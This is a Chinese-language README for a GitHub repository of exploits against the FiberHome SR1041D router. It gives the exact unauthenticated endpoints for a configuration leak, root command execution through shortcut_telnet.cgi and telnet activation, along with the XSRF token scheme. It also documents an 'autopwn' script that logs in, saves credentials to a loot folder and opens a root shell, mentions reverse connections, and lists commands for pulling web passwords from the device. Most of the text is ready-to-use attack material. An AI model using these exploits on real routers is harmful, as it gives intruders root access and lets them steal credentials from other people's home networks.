# FiberHome SR1041D 预认证漏洞研究

FiberHome SR1041D 路由器 Web 管理界面的预认证信息泄露、root 命令执行和 telnet 开启接口的 PoC 与使用说明。

此漏洞是 DeepSeek-V4.1-flash 找到。

## 设备信息

- 型号：FiberHome SR1041D
- 硬件/固件包标识：SR1041D_R1A
- 固件版本：RP0100（中国联通定制版）
- 联通版本号：RP0100
- 平台：MIPS32 big-endian，Linux 4.4.140，Luna SDK 4.0.0

验证版本为上述版本；RP0102、RP0104 等其他版本未验证。

## 固件样本

已上传测试固件：完整升级镜像、rootfs 分区镜像、备份脚本和备份说明。

- Release：<https://github.com/Steve49047/fiberhome-sr1041d-vuln/releases/tag/firmware-rp0100>
- 完整固件：`RP0104_20221127225651.img`
- 大小：`22,733,320` 字节
- SHA256：`97073f94e8accfeb5a54dedcbf7eb5fc5fe0fc85cc4a29660fec705fc5807f89`
- 文件头包含：`SR1041D_R1A`、`WKE2.134.285F1A`、`RP0104`、`RP2114V2.2.1`、`rtl8198d`
- 按固件来源说明，可直接通过官方 Web 升级页面升级；该固件用于移动定制版转联通定制版。
- 备份脚本：`fw_backup.py`
- 备份说明：[docs/firmware-backup.md](docs/firmware-backup.md)

如果设备是移动定制版，可以先测试文档中的漏洞是否存在。测试的官方升级完成后，预认证信息泄露、root 命令执行和 telnet 接口仍然存在。刷机前请先确认硬件版本并完整备份，刷机风险自负。

另外还包含 rootfs 分区镜像：

- 资产：`mtdblock9_rootfs.bin`
- 来源：`/dev/mtdblock9`
- 大小：`12,697,600` 字节
- 格式：SquashFS 4.0，xz
- SHA256：`52056da0f90a74f27a3ef8e30725f944099ad21a39456756e2b8f2640edf6ccc`

rootfs 镜像不是完整刷机包，不能直接用于官方升级页面。详见 [docs/firmware.md](docs/firmware.md)。

## 漏洞概述

### 1. 预认证信息泄露

```text
GET /cgi-bin/ajax?ajaxmethod=get_web_config&_=<random>&token=<urlencoded UA>
```

无需登录即可读取设备配置。

### 2. 预认证 root 命令执行

```text
GET /cgi-bin/shortcut_telnet.cgi?<urlencoded command>
```

无需认证，命令由 Web 服务以 root 权限执行，命令内容会写入 `/var/fiberweb_telnet.sh`。URL 查询串可用长度约 256 字节，长命令请拆分、编码或改用反向连接。

### 3. telnet 开启接口

```text
GET /telnet?enable=1&key=<device-specific-key>
```

key 是设备相关值。端口 23 已经开启时不需要此接口。

### 4. AJAX 调用与 XSRF

- GET：`X-XSRF-TOKEN = sha256(query)`，并附加 `token=<urlencoded User-Agent>`。
- POST：`X-XSRF-TOKEN = sha256(body)`。
- 请求头需要 `X-Requested-With: XMLHttpRequest`。
- 登录流程：先调用 `get_refresh_sessionid`，再用返回的 `sessionid` 调用 `do_login`，密码参数为 `loginpd = sha256(password)`。

## 目录

```text
.
├── autopwn.py               # 一键扫描、登录并进入 shell
├── fh.py                    # AJAX 调用库
├── poc/
│   ├── info_leak.py         # 预认证 get_web_config 信息泄露
│   ├── rce.py               # 预认证命令执行
│   ├── login.py             # Web 登录并保持会话
│   └── enable_telnet.py     # 调用 /telnet 开启接口
├── scripts/
│   └── target_shell.sh      # 交互式 telnet shell
├── docs/
│   └── endpoints.md         # 接口和参数说明
├── LICENSE
└── README.md
```

## 使用

所有示例使用 `<router-ip>` 占位，请替换成你自己的设备地址。默认示例为 `192.168.1.1`。

### 一键扫描

交互式运行，直接输入 IP：

```bash
python3 autopwn.py
```

会先提示 `请输入路由器 IP：`。如果没提取到账号，会继续提示网页用户名和密码；网页登录成功后直接进入 RCE shell，不再询问 root/telnet 密码。只有在网页登录失败或未登录时，进入 shell 前才会提示 root/telnet 密码；有 RCE 时直接回车则使用 RCE shell，没有 RCE 时回车跳过 shell。扫描结果保存到 `loot/<ip>-<时间>/`，按 `exit` 退出 shell。常用默认值集中在 `autopwn.py` 顶部的 `默认IP`、`默认网页用户名`、`默认网页密码`、`默认root密码`、`默认telnet密钥`、`默认超时`、`默认输出目录`，留空则继续交互询问。

纯命令行模式：

```bash
python3 autopwn.py 192.168.1.1
python3 autopwn.py 192.168.1.1 --web-user '<web-user>'
python3 autopwn.py 192.168.1.1 --web-user '<web-user>' --web-password '<web-password>'
python3 autopwn.py 192.168.1.1 --root-password '<root-password>'
python3 autopwn.py 192.168.1.1 --telnet-key '<device-key>'
python3 autopwn.py 192.168.1.1 --no-shell
```

`--root-password` 会走 telnet shell；网页登录成功或没有 root 密码时使用 RCE shell。`--show-secrets` 会把提取到的账号密码打印到终端；默认只写入 `loot/`。`report.json`、`credentials.txt` 和 `property.conf` 都保存在本地输出目录，目录权限为 700，文件权限为 600。`--interactive` 可以在带参数时强制补问缺失值。两个交互式 shell 都支持用 ↑/↓ 翻阅历史命令；输入关机或重启命令后，会提示服务器已重启或已关机、脚本已退出并请稍后再重试。RCE shell 会记住 `cd` 后的当前目录，提示符会同步显示路径。同一个 IP 且网页登录用户名/密码相同时，会复用已有的 `loot/<ip>-...` 目录并更新其中的扫描结果；用户名或密码变化时才创建新目录。

### 信息泄露

```bash
python3 poc/info_leak.py http://192.168.1.1
```

### 预认证命令执行

```bash
python3 poc/rce.py http://192.168.1.1 'uname -a'
```

如果命令没有返回输出，可以用它建立反向连接、写入文件，或执行较短的命令后再读取结果。查询串过长时命令会被截断。

### Web 登录

```bash
python3 poc/login.py http://192.168.1.1 --username '<web-user>'
```

脚本会交互式询问密码，也可以使用环境变量：

```bash
ROUTER_PASS='<your-web-password>' python3 poc/login.py http://192.168.1.1 --username '<web-user>'
```

### 开启 telnet

```bash
python3 poc/enable_telnet.py http://192.168.1.1 --key '<your-device-key>'
```

或者直接使用 shell 脚本：

```bash
TELNET_KEY='<your-device-key>' ./scripts/target_shell.sh 192.168.1.1
```

### 交互式 shell

```bash
./scripts/target_shell.sh 192.168.1.1
```

脚本会提示输入 root/telnet 密码；不会回显。按 `Ctrl-]` 退出。shell 支持用 ↑/↓ 翻阅历史命令；输入 `reboot`、`shutdown`、`poweroff`、`halt`、`init 0/6`、`systemctl reboot/poweroff` 等关机或重启命令后，会提示服务器已重启或已关机、脚本已退出并请稍后再重试。

如果端口 23 已关闭且没有提供 `TELNET_KEY`，脚本会退出；可以先通过 Web 界面、RCE 或其他方式开启 telnet，再重新执行。

### 获取 Web 账号配置

在 root shell 中，Web 账号配置位于：

```text
/var/InternetGatewayDevice/DeviceInfo/X_FH_Account/X_FH_WebUserInfo/property.conf
```

先在设备上把文件用 base64 输出：

```bash
cat /var/InternetGatewayDevice/DeviceInfo/X_FH_Account/X_FH_WebUserInfo/property.conf | base64
```

把输出复制到本地，再解码并提取可打印字段：

```bash
echo '<粘贴 base64 输出>' | base64 -d | strings -a
```

输出中会出现 `WebSuperUsername`、`WebSuperPassword`、`WebUsername`、`WebPassword` 等字段，密码位于对应字段附近。`WebSuper*` 是维护账号，`WebUsername` / `WebPassword` 是登录页使用的用户账号。

读取该文件需要 root 权限；预认证 `get_web_config` 只返回会话和基础信息，不包含该文件内容。

## License

自定义许可证（Custom License），详见 [LICENSE](LICENSE)。

- 允许私人及非商业使用、复制、修改和分发。
- 使用、修改或分发时须保留作者署名并注明出处：`Steve49047`（https://github.com/Steve49047/fiberhome-sr1041d-vuln）。
- 禁止未经作者授权的商业使用；如需商业使用，请先取得作者授权并注明出处。
